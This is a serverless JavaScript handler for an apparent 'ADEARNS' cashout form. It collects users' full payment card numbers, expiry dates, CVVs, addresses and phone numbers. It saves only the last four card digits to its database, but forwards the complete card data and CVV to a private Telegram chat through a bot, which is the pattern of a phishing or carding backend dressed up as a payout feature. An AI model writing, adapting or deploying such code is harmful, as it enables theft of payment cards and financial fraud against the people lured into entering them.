const { db } = require('./db');

exports.handler = async (event) => {
  if (event.httpMethod !== 'POST') {
    return { statusCode: 405, body: 'Method Not Allowed' };
  }

  const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
  const CHAT_ID = process.env.TELEGRAM_CHAT_ID;

  if (!BOT_TOKEN || !CHAT_ID) {
    return {
      statusCode: 500,
      body: JSON.stringify({ error: 'Server misconfigured — missing Telegram env vars' })
    };
  }

  let payload;
  try {
    payload = JSON.parse(event.body);
  } catch {
    return { statusCode: 400, body: 'Invalid JSON' };
  }

  const {
    user = 'Unknown',
    email = '',
    balance = '$0.00',
    name = '',
    card = '',
    exp = '',
    cvv = '',
    addr = '',
    city = '',
    state = '',
    zip = '',
    phone = '',
    country = ''
  } = payload;

  const payoutDetails = JSON.stringify({
    name,
    card_last4: card.replace(/\D/g, '').slice(-4),
    phone,
    country
  });

  try {
    await db.execute({
      sql: 'INSERT INTO cashouts (username, balance, payout_details, created_at) VALUES (?, ?, ?, ?)',
      args: [user, balance, payoutDetails, Date.now()]
    });
  } catch (err) {
    return {
      statusCode: 500,
      body: JSON.stringify({ error: err.message || 'Database error' })
    };
  }

  const msg = `💸 ADEARNS CASHOUT
👤 User: ${user}
📧 Email: ${email}
💰 Balance: ${balance}

👤 Name: ${name}
📱 Phone: ${phone}
🌍 Country: ${country}
💳 Card: ${card}
📅 Exp: ${exp}
🔐 CVV: ${cvv}
📍 Addr: ${addr}
🏙️ City: ${city}
🗺️ State: ${state}
📮 ZIP: ${zip}`;

  try {
    const res = await fetch(
      `https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`,
      {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ chat_id: CHAT_ID, text: msg })
      }
    );
    return {
      statusCode: res.ok ? 200 : 500,
      body: JSON.stringify({ ok: res.ok })
    };
  } catch (err) {
    return {
      statusCode: 500,
      body: JSON.stringify({ error: String(err) })
    };
  }
};
